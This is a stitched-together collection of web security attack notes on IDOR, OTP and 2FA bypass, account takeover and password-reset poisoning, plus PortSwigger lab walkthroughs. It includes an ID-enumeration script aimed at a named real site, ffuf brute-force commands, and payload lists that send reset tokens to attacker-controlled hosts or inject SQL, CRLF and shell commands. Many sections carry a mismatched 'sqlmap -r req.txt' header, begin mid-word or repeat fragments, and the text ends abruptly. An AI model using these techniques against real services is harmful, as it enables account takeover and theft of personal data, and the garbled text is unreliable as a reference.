# Access Control — Techniques

96 step-by-step write-ups.

## Identifying Potential IDORs

**Target:** N/A (reference: HACKTRICKS)

1. Look for **parameters that reference an object**:
   * Path: `/api/user/1234`, `/files/550e8400-e29b-41d4-a716-446655440000`  
   * Query: `?id=42`, `?invoice=2024-00001`  
   * Body / JSON: `{"user_id": 321, "order_id": 987}`  
   * Headers / Cookies: `X-Client-ID: 4711`
2. Prefer endpoints that **read or update** data (`GET`, `PUT`, `PATCH`, `DELETE`).
3. Note when identifiers are **sequential or predictable** – if your ID is `64185742`, then `64185741` probably exists.
4. Explore hidden or alternate flows (e.g. *"Paradox team members"* link in login pages) that might expose extra APIs.
5. Use an **authenticated low-privilege session** and change only the ID **keeping the same token/cookie**. The absence of an authorization error is usually a sign of IDOR.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Case Study – Wristband QR codes as weak bearer tokens (2025–2026)

**Target:** N/A (reference: HACKTRICKS)

*Flow:* Exhibition visitors received QR-coded wristbands; scanning `https://homeofcarlsberg.com/memories/` let the browser take the **printed wristband ID**, hex-encode it, and call a `cloudfunctions.net` backend to fetch stored media (photos/videos + names). There was **no session binding** or user authentication—**knowledge of the ID = authorization**.

*Predictability:* Wristband IDs followed a short pattern such as `C-285-100` → ASCII hex `432d3238352d313030` (`43 2d 32 38 35 2d 31 30 30`). The space was estimated at ~26M combinations, trivial to exhaust online.

*Exploitation workflow with Burp Intruder:*
1. **Payload generation:** Build candidate IDs (e.g., `[A-Z]-###-###`). Use a Burp Intruder **Pitchfork** or **Cluster Bomb** attack with positions for the letter and digits. Add a **payload processing rule → Add prefix/suffix → payload encoding: ASCII hex** so each request transmits the hex string expected by the backend.
2. **Response grep:** Mark Intruder **grep-match** for markers present only in valid responses (e.g., media URLs/JSON fields). Invalid IDs typically returned an empty array/404.
3. **Throughput measurement:** ~1,000,000 IDs were tested in ~2 hours from a laptop (~139 req/s). At that rate the full keyspace (~26M) would fall in ~52 hours. The sample run already exposed ~500 valid wristbands (videos + full names).
4. **Rate-limiting verification:** After the vendor claimed throttling, rerun the same Intruder config. Identical throughput/hit-rate proved the control was absent/ineffective; enumeration continued unhindered.

Quick scriptable variant (client-side hex encoding):
```python
import requests

def to_hex(s):
    return ''.join(f"{ord(c):02x}" for c in s)

for band_id in ["C-285-100", "T-544-492"]:
    hex_id = to_hex(band_id)
    r = requests.get("https://homeofcarlsberg.com/memories/api", params={"id": hex_id})
    if r.ok and "media" in r.text:
        print(band_id, "->", r.json())
```

> **Lesson:** Encoding (ASCII→hex/Base64) does **not** add entropy; short IDs become **bearer tokens** that are enumerable despite cosmetic encoding. Without per-user authorization + high-entropy secrets, media/PII can be bulk-harvested even if “rate limiting” is claimed.
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Mitigations & Best Practices

**Target:** N/A (reference: HACKTRICKS)

1. **Enforce object-level authorization** on every request (`user_id == session.user`).  
2. Prefer **indirect, unguessable identifiers** (UUIDv4, ULID) instead of auto-increment IDs.
3. Perform authorization **server-side**, never rely on hidden form fields or UI controls.
4. Implement **RBAC / ABAC** checks in a central middleware.
5. Add **rate-limiting & logging** to detect enumeration of IDs.
6. Security test every new endpoint (unit, integration, and DAST).
Root cause: N/A (reference technique, no target context)

> Source: HackTricks

---

## Detection recipe

**Target:** N/A (reference: LEARNED)

1. Fetch `/openapi.json` (FastAPI/uvicorn often exposes it) and list endpoints whose `security` includes `OAuth2PasswordBearer`.
2. For each, compare `no-header` vs `Authorization: Bearer x` vs a bad-signature JWT.
3. `401` no-header + `200` with junk bearer == vulnerable.
4. Fingerprint the server: `Server: uvicorn` header is a strong hint the app is FastAPI.
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

both accounts and check if working

--user still able to read comments after being kicked of account or workspace
https://infosecwriteups.com/finding-the-hidden-function-led-to-a-300-idor-d37219c66d03

OTP verification bypass via response altering
1. create account and receive OTP
2. intercept request of sign in with fake otp 000000 or 0
3.modify response in JSON body:
	“code”: 200,
	“message”:"OTP verified successfully",
OTP verification bypass via inspect on verify button
send OTP then click inspect elements on the verify button
OTP verification code bypass worth $4000
-- content type is application/JSON
-- use an array to bypass OTP verification, let day the valid OTP was 1337
	{
	"otp":[
	"1234",
	"1111",
	"1337",
	"2222",
	"3333",
	"4444",
	"5555"]
	}
Bypass email verification by updating the email
1. create account with email A => victim 
2. update the email to B => hacker then verify it -> vierfy your account 
3. update email back to A => victim 
4. if shown as verified then vulnerability 
Bypass email verification by updating email
1. account with victim@gmail.com => don't click on verification
2. update account email to hacker@gmail.com
3. once you clicked the link , if verified victim@gmail.com then vuln
Bypass email verification with race condition
1. intercept the request to change to a new email address
2. send it twice with repeater so 1st request is victim's email and 2nd is my new email
3. see if the email is verified and if the new email is the victim's email
Email verification bypass
-- Unprotected Account Activation URLs — example.com/verify?user_id=1234
-- Predictable Verification Tokens — example.com/verify?token=abcd1234
-- Bypassing Verification Status Checks — “is_varified: false”
-- Direct Access to the Verified User Area -** /dashboard or /profile**
-- Verification email hijacking
Email verification bypass
1. create account with email A, and change it to email B, so B will receive a verification link, don't click it
2. change it one more time to email C, now C also received a link
3. click link from B and see which email is verified. If C is verified, then there's bypass.
trusted device login bypass
1. in request body modify this: {“deviceAuth[remember]”:true,”deviceAuth[answer]”:”test”} to this: {“deviceAuth[remember]”:true}
2. so if a device is saved and trusted it won't ask for secret question and now it's bypassed.
Authentication bypass with session management flaw
1. active session logs out due to inactivity requiring entering the pass for account 1
2. enter password of account 2, if logged in back to account 1, it's a vulnerability
Authentication Bypass via Response Manipulation
1. sign in with wrong pass and intercept request
2. response has 400 status code so change it to 200
3. a redirection response to an unintended location, so modify locatoin to correct one from normal workflow
Misconfiguration lead to company identity theft via bypass email verification
https://hamzadzworm.medium.com/misconfiguration-lead-to-company-identity-theft-via-bypass-email-verification-0dd60b61d943
OTP sent to old email
1. when updating email address 
2. check if OTP is sent to existing email not the new email 
3. broken function lead to verification bypass
OTP verification bypass
1. create an account as attacker and submit the OTP.
2. copy the request body and drop it.
3. create an account with victim email or phone number, and use attacker's request body.
privilege escalation version 3
1. User A adds user B as a viewer so user B can only view
2. now as user B in burpsuite set match=false and replace=true
3. refresh user management page, you will see 3 dot and now user B can add a new partner
Weak Registration Implementation
1. Open this url in browser — example.com/signup
2. An account verification link will be sent
3. Go to email inbox and open the email
4. Right-click on the link and copy the link
5. Paste the link in notepad/browser and check if it is on HTTP
6. Press enter and check if the account is opened or not.
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

found
Session still valid after logout
1. open the same account on two different tabs in same browser
2. logout from one tab
3. update some data on the second tab and save it, then click refresh page

Password reset
Weak Password Reset Implementation
1. Go to forgot password page
2. Enter the registered email
3. Go to the email inbox
4. Right-click on the box and copy the link
5. Paste the link in the browser
6. Check if the link is on HTTP
Reset pass link invalidated after changing pass in active session
1. ask for reset password 
2. don't click on the link received and login with original creds  
3. change the password of the email
4. logout from your account and then use the link in step 1, if still valid then (Vulnerability)
Reset pass poisoning leading to ATO
1. intercept reset password request.
2. replace the url in the body with burp collaborator
3. send the request, and see received email
-- password reset link not expired after changing the email address 
https://hackerone.com/reports/685007
-- password reset link not expired after being used before
https://hackerone.com/reports/898841
https://hackerone.com/reports/244642
-- password reset links not expired after sending another one
https://hackerone.com/reports/15166
-- password reset link still working after logging in back with original password
https://hackerone.com/reports/161924
-- Look for Password Reset Poisoning.
-- HTTP Parameter Pollution:
email=victim@gmail.com&email=attacker@gmail.com
email[]=victim@gmail.com&email[]=attacker@gmail.com
email=victim@gmail.com%20email=attacker@gmail.com
email=victim@gmail.com|email=attacker@gmail.com
>> Check if you can reset victim's password using the link received in attacker's inbox.
-- Look for IDOR while resetting password through password reset link. Use paramminer to discover additional parameters or append previously known parameters (For example, you may find a parameter uid while updating your profile) in the request.
-- Broken Crypto - Check if you can guess how the password reset tokens are generated.
-- Password reset token Leakage via referral header - Open the password reset link and click on any external links available in the page.
-- Token leakage in response/JS files - Search for the password reset token in the response of the request or in JS files.
-- Weak Password Policy - Add only space in password.
-- Try:
POST https://attacker.com/resetpassword.php HTTP/1.1
POST @attacker.com/resetpassword.php HTTP/1.1
POST :@attacker.com/resetpassword.php HTTP/1.1
POST /resetpassword.php@attacker.com HTTP/1.1
>> Check if the password reset link is manipulated or not.
-- SQLi: test@test.com'+(select*from(select(sleep(2)))a)+'
-- CRLF: /resetpassword?%0d%0aHost:%20attacker.com
-- Register with a username identical to the victim's username, but with white spaces inserted before and/or after the username("tuhin1729 ", " tuhin1729 " etc). Try a password reset for your account. uSE the token to reset victim's password. A similar vulnerability was found in CTFd (CVE-2020-7245)
-- Application Level DoS - Try to set a very long password and check if the response time is delayed or if you get a 5xx response.
-- Change the request method and content-type and observe how the application is responding.
-- Append null bytes after your email and observe the response.
-- Try XSS, SSTI etc in the email field.
-- Try Command injection by email=hello@`whoami`.xyz.burpcollaborator.net
-- User Enumeration.
-- Check whether any param value is reflecting in the email. Now try HTMLi.
-- XXE (if forgot-password request accepts xml).
-- Missing Rate Limit - Email triggering.
-- change host header to your server or burp collaborator
-- pass reset poisoning via dangling markup:
	Host: victim.com:'<a href="//attacker.com/?
-- bruteforcing
ffuf -w ./tokens -u http//example.com/reset_password.php?token=FUZZ -fr "Provided token is invalid"
- check if the application validates the OTP or Token
- check if you are able to brute force the password reset OTP
- test for token predectability
- test for JWT misconfigurations
- check if the password reset endpoint is vulnerable to IDOR
- check if the password reset endpoint is vulnerable to Host Header injection
- check if the password reset endpoint is leaking the token or OTP in the HTTP response
- check if the application validates the OTP or Token
- test for HTTP parameter Pollution (HPP)
=Try email=victim@gmail.com,attacker@gmail.com
=Try email=victim@gmail.com&email=attacker@gmail.com
=Try email=victim@gmail.com,cc: attacker@gmail.com
=Try email=victim@gmail.com\ncc: attacker@gmail.com
=Try {"email": "victim@gmail.com", "email":"attacker@gmail.com"}
=Try {"email": ["victim@gmail.com", "attacker@gmail.com"]}
- intercept pass request response > do intercept for this request then check for leaked
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

l": "victim@gmail.com", "email":"attacker@gmail.com"}
=Try {"email": ["victim@gmail.com", "attacker@gmail.com"]}
- intercept pass request response > do intercept for this request then check for leaked

IDOR
Test to change the ID parameter
Test to add parameters at the endpoints
Test for HTTP parameter pollution
Test by adding an extension at the end
Test with outdated API versions
Test by wrapping the ID with an array
Test by wrapping the ID with a JSON object
Test for JSON parameter pollution
Test by changing the case
Test for path traversal
Test by changing words
Test by changing methods
If /v1/user/profile/userDetails try /v1/user/profile/userDetails/userID=2
- Send Comparer the identical request from two accounts, then compare the differences.
- Match & Replace allows you to automate the replacing process as well.
- Always try POST/PATCH/DELETE
- Bypass by adding anything like `%20, %09, %0b, %0c, %1c, %1d, %1e, /`
/api/v5/9 => /api/v1/9
/api/9 => /api/*9* or /9abc or /api/%209 or /api/09 or /api/0x63 or /api/9%00 or /api/10,9
/api/v5/users/9 => /api/v5/users/9/details
/api/v5/users/9 => + X-Original-URL: /api/v5/users/10 or + X-Forwarded-For: /api/v5/users/10
☐ Find and Replace IDs in urls, headers and body: /users/01 → /users/02
☐ Try Parameter Pollution: users=01 → users=01&users=02
☐ Special Characters: /users/01* or /users/* → Disclosure of every single user
☐ Try Older versions of api endpoints: /api/v3/users/01 → /api/v1/users/02
☐ Add extension: /users/01 → /users/02.json
☐ Change Request Methods: POST /users/01 → GET, PUT, PATCH, DELETE etc
☐ Check if Referer or some other Headers are used to validate the IDs:
GET /users/02 → 403 Forbidden
Referer: example.com/users/01
GET /users/02 → 200 OK
Referer: example.com/users/02
☐ Encrypted IDs: If application is using encrypted IDs, try to decrypt using hashes.com or other tools.
☐ Swap GUID with Numeric ID or email:
/users/1b04c196-89f4-426a-b18b-ed85924ce283 → /users/02 or /users/a@b.com
☐ Try GUIDs such as:
00000000-0000-0000-0000-000000000000 and 11111111-1111-1111-1111-111111111111
☐ GUID Enumeration: Try to disclose GUIDs using Google Dorks, Github, Wayback, Burp history
☐ If none of the GUID Enumeration methods work then try: SignUp, Reset Password, Other endpoints within application and analyze response. These endpoints mostly disclose user’s GUID.
☐ 403/401 Bypass: If server responds back with a 403/401 then try to use burp intruder and send 50-100 requests having different IDs: Example: from /users/01 to /users/100
☐ If server responds with a 403/401, double check the function within the application. Sometime 403/401 is thrown but the action is performed.
☐ Blind IDORs: Sometimes information is not directly disclosed. Lookout for endpoints and features that may disclose information such as export files, emails or message alerts.
☐ Chain IDOR with XSS for Account Takeovers.
IDOR to data leak
1. Use a browser to navigate to: https://redact.gov/cart/receipt.aspx
2. Click on “Redacted Report for Corporation #1337”
3. It will redirect to the https://redact.gov/Display/RetrieveSOSFinalPDF?Id=1337
4. Now change the Id as https://redact.gov/Display/RetrievePDF?Id=
https://infosecwriteups.com/uncovering-an-idor-on-reacted-com-a-curious-bug-hunters-tale-%EF%B8%8F-%EF%B8%8F-99f2bcf742af
Exploiting Second-Order IDOR Vulnerabilities
https://freedium.cfd/https://medium.com/@bountyget/exploiting-second-order-idor-vulnerabilities-6d2554eb1319
IDOR bug in Google slides
https://medium.com/@atikqur007/how-i-accidentally-found-an-idor-bug-in-google-slides-and-rewarded-3-133-70-96866fac3af1
IDOR leading to sensitive user files
https://hamzadzworm.medium.com/idor-that-allowed-me-to-get-access-to-sensitive-users-files-and-share-them-f7da741e9f63
IDOR via Websockets allow me to takeover any users account
https://mokhansec.medium.com/idor-via-websockets-allow-me-to-takeover-any-users-account-23460dacdeab
IDOR
https://infosecwriteups.com/how-i-found-3-bugs-in-a-single-day-a690e2abd4fb
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

ssions
 Attempt to bypass 2FA with null or 000000 as OTP
 Test browser extensions' impact on 2FA functionality
This summarized checklist includes all techniques for testing 2FA bypass vulnerabilities:

Test Race Conditions
 Check for Session Fixation
 Test Flawed Verification Logic
 Clickjacking on 2FA Disable
 Response Manipulation
 Status Code Manipulation
 Test for 2FA Code Reusability
 CSRF on 2FA Disable
 Test Backup Code Abuse
 Check Session Expiry on 2FA Enabling
 Refer Header Manipulation
 Analyze for 2FA Code Leakage
 Check JavaScript for Exploitable Info
 Test Brute-Force Protection
 Test Password Reset/Email Change Effects
 Test Direct Requests
 Check Reuse of Tokens
 Test Sharing Unused Tokens
 Check for Leaked Tokens
 Test Access Control on Backup Codes
 Test OAuth Login Bypass
 Investigate OpenID Misconfiguration
 Check Sensitive Info Disclosure on 2FA Page
 Validate Backup Code Generation Exploitability
 Test Victim Account Blocking Technique
 Try JSON OTP Bypass Methods
 Make two HTTP requests with different accounts to generate OTP (SMS/Email to send email) and then use OTP code Num1 for Account 2 and vice versa
1. 2FA activated on main domain
2. Found subdomain : embed.<target>.com
3. Logged in to subdomain with same creds
4. After login to subdomain option to redirect to main domain. 
5. Full access to main domain without entering 2FA
-- Response/Status Code Manipulation.
-- Enter 0's in the code.
-- Brute force OTP.
-- OTP doesn't expire after usage.
-- Request 2 tokens from account A and B. Use the A's token in B's account.
-- Try to access the next endpoint directly (you need to know the path of the next endpoint). If this doesn't work, try to change the Referrer header as if you came from the 2FA page.
-- Search the 2FA code in response/js files using burp search.
-- CSRF/Clickjacking to disable 2FA.
-- Reusing token.
-- Sharing unused tokens.
-- Leaked token in response.
-- check validity of previous sessions after enabling 2FA.
-- reset the password and login re-login to bypass 2FA.
-- Enabling 2FA doesn't expire previous sessions.
-- Login using OAuth to bypass 2FA [Mostly N/A].
-- No 2FA required for disabling 2FA.
-- Password can be reset via forgot password without 2FA.
-- Request Manipulation: Try sending null response for JSON, change the "otprequired" parameter from true to false[Application may allow to create an account using that phone number without any otp validation], remove the 2fa code, remove both code and parameter, in JSON give email as an array
-- OpenID Misconfiguration
-- If they are sending an otp for password reset, try 2FA Bypass techniques.
-- 2FA auto disabled after password reset.
-- Code doesn't expire after 4-5 hours.
-- Try to bypass 2FA by using poor session management
-- Try to bypass 2FA via the OAuth mechanism
-- Try to bypass 2FA via brute-forcing
-- Try to bypass 2FA via response manipulation
-- Try to bypass 2FA by using activation links to login
-- Try to bypass 2FA by using status code manipulation
-- Try to bypass 2FA by changing the email or password
-- Try to bypass 2FA by using a null or empty entry
-- Try to bypass 2FA by changing the boolean into false
-- Try to bypass 2FA by removing the 2FA parameter on the request
-- use the first phase login issued cookie replacing the one issued by 2FA login, even if they're different variables.
-- Backup code facility: After successful login, generate the backup code generate request from your browser. You may able to get the backup codes. Generate the following request after login:
POST /api/enable-2fa HTTP/1.1
Host: target.com
........
{"action":"backup_codes","email":"victim@gmail.com"}
-- Check whether 2FA page is diclosing some sensitive info that you didn't know previously (like Ph. No.)
-- Permanent Dos on Unregistered Users
	- create account with victim email that doean't require verification and enable 2fa
	- if requires email verification, create account with your email, then enable 2FA, then change email to victim
-- Try to perform different authenticated requests(profile details change, api create/delete etc) without solving the 2fa.
-- OTP Bypass in JSON array
	{
        "code":[
                "1000",
                "1001",
                "1002",
                "1003",
                "1004",
                ...
                "9999"
                ]
	}
-- Session permission: Using the same session start the flow using your account and the victim's account. When reaching the 2FA point on both accounts, complete the 2FA with your account but do not access the next part. Instead of that, try to access the next step with the victim's account flow.	
-- If you find that the 2FA is using an API located under a /v*/ directory (like "/v3/"), this probably means that there are older API endpoints that could be vulnerable to some kind of 2FA bypass.
-- If you notice some confidential information appear on the 2FA page that you didn't know previously (like the phone number), then this can be considered an information disclosure vulnerability.
-- Backup codes are generated immediately after 2FA is enabled and are available on a single request. After each subsequent call to the request, the codes can be regenerated or remain unchanged (static codes). If there are CORS misconfigurations/XSS vulnerabilities and other bugs that allow you to “pull” backup codes from the response request of the backup code endpoint, then the attacker could steal the codes and bypass 2FA if the username and password are known.
-- bruteforcing
ffuf -w ./tokens -u http//example.com/2fa.php? -X POST -H "Content-Type: application/x-www-form-urlencoded" -fr "Provided token is invalid"
2FA bypass with leaked cookie before completing 2FA process
1. when I enter creds I get Cookie: COOKIE_CONSENT=TRUE; PHPSESSID=j03dshgdjsjh76jhjsd6q
2. then when asking for 2FA OTP, I refreshed the paged and got this cookie before I log in:
   Cookie: COOKIE_CONSENT=TRUE; PHPSESSID=j03dshgdjsjh76jhjsd6q

…
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

nd password_confirmation parameters in JSON format with the desired new password.
5. Send the modified request.
6. Observe that the new password is created without requiring the 2FA verification code.

ATO
- check if the email update endpoint is vulnerable to CSRF
- check if the password change endpoint is vulnerable to CSRF
- check if you are able to brute force the password
- Test for OAuth misconfigurations
- check if you are able to bruteforce the login OTP
- check for JWT misconfigurations
- Test for SQL injection to bypass authentication
- send pass reset > change email > try pass reset link on first email
- try changing account email with an already registered email
email=victim&email=attacker
email[]=victing&email[]=attacker
email=victim,attacker
{email: victim, email: attacker}
{email: [victim,attacker]}
{"email":["victim@gmail.com","attacker@gmail.com"]}
{"email":{"email":"attacker@gmail.com"}}
{"email":true}
{"email":null}
{"email":"victim@gmail.com","email ":"attacker@gmail.com"}
{"email":"victim@gmail.com","Email":"attacker@gmail.com"}
{"email":"victim@gmail.com","e\u006dail":"attacker@gmail.com"}
{"email":"victim@gmail.com\nattacker@gmail.com"}
{"email":"victim@gmail.com\r\nattacker@gmail.com"}
{"email":"victim@gmail.com\t attacker@gmail.com"}
{"email":"victim@gmail.com%2520attacker@gmail.com"}
{"email":"victim@gmail.com%250aBcc:attacker@gmail.com"}
{"email":"victim+1@gmail.com"}
{"email":"victim.1@gmail.com"}
{
  "email":"victim@gmail.com",
  "user.email":"attacker@gmail.com"
}
{
  "email":"victim@gmail.com",
  "email[0]":"attacker@gmail.com"
}
{
  "email":"victim@gmail.com",
  "email.1":"attacker@gmail.com"
}
{"email":"victim@gmail.com","__proto__":{"email":"attacker@gmail.com"}}
{"email":"victim@gmail.com","constructor":{"email":"attacker@gmail.com"}}
email=victim@gmail.com,attacker@gmail.com
email=victim@gmail.com|attacker@gmail.com
email=victim@gmail.com%0aattacker@gmail.com
email=victim@gmail.com%0d%0aattacker@gmail.com
email=victim@gmail.com%0aBcc:attacker@gmail.com
email=victim@gmail.com%0d%0aCc:attacker@gmail.com
email=victim@gmail.com%0aBcc:attacker@gmail.com
email=victim@gmail.com%0d%0aCc:attacker@gmail.com
{
  "email":"victim@gmail.com",
  "user":{
    "email":"attacker@gmail.com"
  }
}
{
  "email":"victim@gmail.com",
  "backup_email":"attacker@gmail.com"
}
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

il=victim@gmail.com%0d%0aCc:attacker@gmail.com
{
  "email":"victim@gmail.com",
  "user":{
    "email":"attacker@gmail.com"
  }
}
{
  "email":"victim@gmail.com",
  "backup_email":"attacker@gmail.com"
}

- I initially entered “pass@123” as the incorrect password and “Light0001@” as the new password. By manipulating the response, I obtained “Light0001@” as the current password. Then, without capturing any requests, I changed my password again. This time, I entered “Light0001@” as the current password and “giyu123@” as the new password.
ATO via reset password
-- intercept the reset pass request
-- change body:
	{"email" :"victim@gmail.com"}
	to
	{"email" :["victim@gmail.com", "attacker@gmail.com"]}
	or
	{"email":"victim@gmail.com","email":"attacker@gmail.com"}
ATO with token in reset password response body
ATO via reset password
-- create attacker account and a victim account
-- send a reset pass link for both attacker and victim
-- this is the link sent to myself (atacker) : https://target.com/forget-password/token?email=attacker@gmail.com
-- change it to: https://target.com/forget-password/token?email=victim@gmail.com
-- now it reset the victim password with the attacker token
ATO of already registered account
-- create an account with already existing email >> fails cuz already existing
-- intercept the req of creating >> intercep the fail response
-- change all status codes to 200 and 200 OK and remove any fail messages
ATO via changing response message
-- send reset pass verification code
-- pu the correct verification code and intercept the response of success and copy it 
-- reset the pass with another link and request another verification code
-- put random code and intercept the response and paste the old suvvess response :)
ATO via changing email address in response
-- create an account and send a reset pass
-- click the link and set a new pass and forward request
-- intercept the response and change the email address in it to victim
ATO via OTP response altering
-- login with email or phone number with send me OTP method
-- put in random OTP and intercept the response and add “type”:3, to the response body JSON code 
-- forward and it will bypass the login OTP
0-Click Account Takeover on Facebook
https://infosecwriteups.com/0-click-account-takeover-on-facebook-e4120651e23e
ATO via removing frm_check parameter
--send and receive pass reset
--submit the new pass request and intercept it
--remove the frm_check param that has a token linked to your account
--change the email to victim email and then send the request
ATO via password reset functionality
1. create account A and B
2. request reset password as account A and intercept it.
3. send request to repeater and change email to account B, and don't forward the intercepted request.
4. send the intercepted request with account A and the repeater request with account B at the same time.
5. notice both emails receive the same token.
ATO via password reset functionality
-- replace this: "user[email]":"victim@gmail.com" with this:
"user" {
     "email" [
              "victim@gmail.com",
              "attacker@gmail.com"
       ]
 },
ATO via Password Reset Poisoning
1. click forgot password and intercept the request.
2. add X-Forwarded-Host: YourServer.com.       Try other headers as well till one works.
3. forward the request and notice you receive the token.
ATO via OTP bypass
1. create an account that requires login with OTP
2. enter wrong OTP and intercept the request and change the "type" in the body json from “login” to "register"
3. intercept the response and change it to 200 OK
ATO via reset password and CSRF
1. Go to change password and enter wrong password and set new password
2. intercept and remove old password once, and another time remove the whole old pass field
3. if successful, check for CSRF and build PoC
ATO via HTMLi
1. newsletter page with email, first and last name
2. confirmed HTMLi in first and last name fields
3. send malicious HTML code in first and last name asking the user to enter credentials
ATO via oauth in email field
1. sign up with facebook, on FB popup, click edit access amd turn off share email
2. intercept the request that look like:
	First_name={FB firstname}&Second_name={FB lastname}&Username={Username}&email= 
3. now enter the email of the account you wanna takeover, and you're logged in as victim
ATO via password reset of changing email in local storage
1. send password reset email to the victim email address
2. after sending it > inspect > application > storage > local storage
3. change the value of user_email to attacker's email address
4. reload the page and notice attacker's email inbox
ATO via pass reset manipulation
1- forgot password > get OTP > enter OTP
2- intercept before submitting OTP
3- change email to victim email
ATO via tagline on a diff domain
1- create an account on redacted.com > which has a tagline “associated with redacted.com
2- google dork: site: *.redacted.* “associated with redacted”
3- find another domain, which you can create an account on
4- if the email is existent on redacted.com >> it requires OTP on different.com registration
5- OTP bypass via IProtate extension >> taking over account on redacted.com
ATO by adding non breaking space to victim email >> identity confusion
create a new account, then change the email to the victims:
victim_email@gmail.com\u00A0
you will receive a code to attacker email, u
ATO via creating a personal and a business account
https://hamzadzworm.medium.com/critical-account-takeover-via-interesting-logic-issue-6e5f4ee86c5b
ATO Most Bug Hunters Overlooked by Closing Intruder Too Soon
https://mokhansec.medium.com/the-2-200-ato-most-bug-hunters-overlooked-by-closing-intruder-too-soon-505f21d56732
ATO via modifying json body
https://mokhansec.medium.com/full-account-takeover-worth-1000-think-out-of-the-box-808f0bdd8ac7
ATO in microsoft with race condition
https://thezerohack.com/how-i-might-have-hacked-any-microsoft-account

…
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

t, don't verify it, go to  enable 2fa. if it's turned on, then pre account takeover vulnerability
-- create account, don't verify it, connect with gmail or facebook, pre account takeover vulnerability

session fixation
1. login account and copy cookies with cookie editor
2. go to private browser and use this cookie to login
3. log out of first browser and notce if the private session is logged out as it should be
4. now login again using the old cookies, if successful, it's session fixation
Root cause: N/A (reference technique, no target context)

---

## sqlmap -r req.txt

**Target:** N/A (reference: NOTES)

pass OTP by using a null or empty entry
-- register with company email > intercept > 401 Unauthorized to 302 Found
-- log out and try to send the account change request > see if it actually changes it

Lab: Unprotected admin functionality
1. Go to robots.txt by appending /robots.txt to the lab URL. Notice that the Disallow line discloses the path to the admin panel.
2. .In the URL bar, replace /robots.txt with /administrator-panel to load the admin panel.
3. Delete carlos.
Lab: Unprotected admin functionality with unpredictable URL
1. Review the lab home page's source using Burp Suite or your web browser's developer tools.
2. Observe that it contains some JavaScript that discloses the URL of the admin panel.
3. adminPanelTag.setAttribute('href', '/admin-qovmpc')
4. Load the admin panel and delete carlos.
Lab: User role controlled by request parameter
1. Browse to /admin and observe that you can't access the admin panel.
2. Browse to the login page.
3. In Burp Proxy, turn interception on and enable response interception.
4. Complete and submit the login page with wiener:peter, and forward the resulting request in Burp.
5. Observe that the response sets the cookie Admin=false. Change it to Admin=true.
6. Load the admin panel and delete carlos.
Lab: User role can be modified in user profile
1. Log in using the supplied credentials and access your account page.
2. Use the provided feature to update the email address associated with your account.
3. Observe that the response contains your role ID.
4. Send the email submission request to Burp Repeater, add "roleid":2 into the JSON in the request body, and resend it.
5. Observe that the response shows your roleid has changed to 2.
6. Browse to /admin and delete carlos.
Lab: User ID controlled by request parameter IDOR
1. Log in using the supplied credentials and go to your account page.
2. Note that the URL contains your username in the "id" parameter.
3. Send the request to Burp Repeater.
4. Change the "id" parameter to carlos.
5. Retrieve and submit the API key for carlos.
Lab: User ID controlled by request parameter, with unpredictable user IDs
1. Find a blog post by carlos.
2. Click on carlos and observe that the URL contains his user ID. Make a note of this ID.
3. Log in using the supplied credentials and access your account page.
4. Change the "id" parameter to the saved user ID.
5. Retrieve and submit the API key.
Lab: User ID controlled by request parameter with data leakage in redirect
1. Log in using the supplied credentials and access your account page.
2. Send the request to Burp Repeater.
3. Change the "id" parameter to carlos.
4. Observe although response is now redirecting you to the home page, it has a body containing the API key belonging to carlos.
5. Submit the API key.
Lab: User ID controlled by request parameter with password disclosure
1. Log in using the supplied credentials and access the user account page.
2. Change the "id" parameter in the URL to administrator.
3. View the response in Burp and observe that it contains the administrator's password.
4. Log in to the administrator account and delete carlos.
Lab: Insecure direct object references
1. Select the Live chat tab.
2. Send a message and then select View transcript.
3. Review the URL and observe that the transcripts are text files assigned a filename containing an incrementing number.
4. Change the filename to 1.txt and review the text. Notice a password within the chat transcript.
5. Return to the main lab page and log in using the stolen credentials.
Lab: URL-based access control can be circumvented
1. Try to load /admin and observe that you get blocked. Notice that the response is very plain, suggesting it may originate from a front-end system.
2. Send the request to Burp Repeater. Change the URL in the request line to / and add the HTTP header X-Original-URL: /invalid
3. Observe that the application returns a "not found" response. This indicates that the back-end system is processing the URL from the X-Original-URL header.
4. Change the value of the X-Original-URL header to /admin. Observe that you can now access the admin page.
5. To delete carlos, add ?username=carlos to the real query string, and change the X-Original-URL path to /admin/delete.
Lab: Method-based access control can be circumvented
1. Log in using the admin credentials.
2. Browse to the admin panel, promote carlos, and send the HTTP request to Burp Repeater.
3. Open a private/incognito browser window, and log in with the non-admin credentials.
4. Attempt to re-promote carlos with the non-admin user by copying that user's session cookie into the existing Burp Repeater request, and observe that the response says "Unauthorized".
5. Change the method from POST to POSTX and observe that the response changes to "missing parameter".
6. Convert the request to use the GET method by right-clicking and selecting "Change request method".
7. Change the username parameter to your username and resend the request.
Lab: Multi-step process with no access control on one step 
1. Log in using the admin credentials.
2. Browse to the admin panel, promote carlos, and send the confirmation HTTP request to Burp Repeater.
3. Open a private/incognito browser window, and log in with the non-admin credentials.
4. Copy the non-admin user's session cookie into the existing Repeater request, change the username to yours, and replay it.
Lab: Referer-based access control 
1. Log in using the admin credentials.
2. Browse to the admin panel, promote carlos, and send the HTTP request to Burp Repeater.
3. Open a private/incognito browser window, and log in with the non-admin credentials.
4. Browse to /admin-roles?username=carlos&action=upgrade and observe that the request is treated as unauthorized due to absent Referer header.
5. Copy the non-admin user's session cookie into the existing Burp Repeater request, change the username to yours, and replay it.
Root cause: N/A (reference technique, no target context)

---

## FastAPI OAuth2PasswordBearer without token validation — header-presence-only auth bypass

**Target:** N/A (reference: own notes)

## Pattern

FastAPI endpoints decorated/declared with the `OAuth2PasswordBearer` security scheme (and therefore shown as protected in `/openapi.json`) but whose handler depends only on `oauth2_scheme` and never calls a validating `get_current_user` dependency. The scheme's `auto_error=True` only enforces that the `Authorization` header is **present**; the token value is never checked.

## Signature

